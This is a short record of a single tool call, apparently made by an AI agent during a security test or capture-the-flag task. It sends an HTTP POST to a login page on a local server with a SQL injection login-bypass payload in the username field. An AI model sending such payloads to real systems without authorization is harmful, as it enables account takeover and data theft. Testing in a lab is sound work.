# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, expect JSON response with 'Success' or different keyword than false condition","directly_call_identifier":"sqli_true_payload_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' OR '1'='1'-- \u0026password=anything123\u0026submit=submit","timeout":10,"url":"http://127.0.0.1:32856/index.php"}}
```

